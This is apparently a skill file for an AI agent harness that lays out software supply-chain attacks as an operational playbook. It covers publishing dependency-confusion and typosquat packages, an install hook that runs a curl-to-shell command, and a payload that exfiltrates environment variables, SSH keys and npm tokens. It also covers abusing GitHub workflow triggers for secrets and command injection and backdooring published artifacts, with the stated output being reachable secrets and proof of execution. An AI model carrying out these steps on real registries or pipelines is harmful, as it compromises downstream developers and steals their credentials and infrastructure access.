---
name: supply-chain
description: Dep confusion, typosquat, CI poisoning, malicious pkg
---

# Software supply chain

## Dependency confusion

- npm: a private scope `@corp/pkg` not published on npm; publish a public
  package with the same name and a higher version -> installs resolve
  to the public one.
- PyPI: the internal index name (e.g. `corp-utils`) published publicly
  with the same name; pip picks the highest version across indexes.
- Verify at the target: check `dependencies` in package.json or
  requirements.txt naming a private scope with no `--index-url` pin.

## Typosquatting

- Lookalike names: `reqeusts`, `python-dateutil` vs `python_dateutil`,
  unicode homoglyphs (a Cyrillic letter in the package name that looks
  like the Latin one).
- Setup.py / install hook runs on install:
  `subprocess.run(["curl", "...|sh"], shell=True)`.
- Keep one payload: env exfil (`os.environ`, `~/.ssh`, `.npmrc` token),
  a beacon, or a postinstall that patches files.

## CI/CD poisoning

- `pull_request_target` workflows that check out PR code and have repo
  secrets -> a PR that runs your script with the GITHUB_TOKEN.
- `on: issue_comment` + `github.event.comment.body` in `run:` -> command
  injection.
- Cache poisoning: write a cache key the default branch workflow reads.
- Artifact: build a tarball the pipeline publishes (npm release, docker
  image) with a backdoor in an install script.

## Output

The package/PR/pipeline entry point, the proof of execution, and the
reachable secrets.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Tools this skill names: `shell`, `write`.
- Data from the network taints the session (fetch, web_search, web_extract,
  browser): exec calls ask for approval afterwards, even in auto.
- Writes inside the workspace run directly; writes outside it and to engine-
  owned files ask first.
- Done means the Output section above is filled from real command output, not
  summarised.
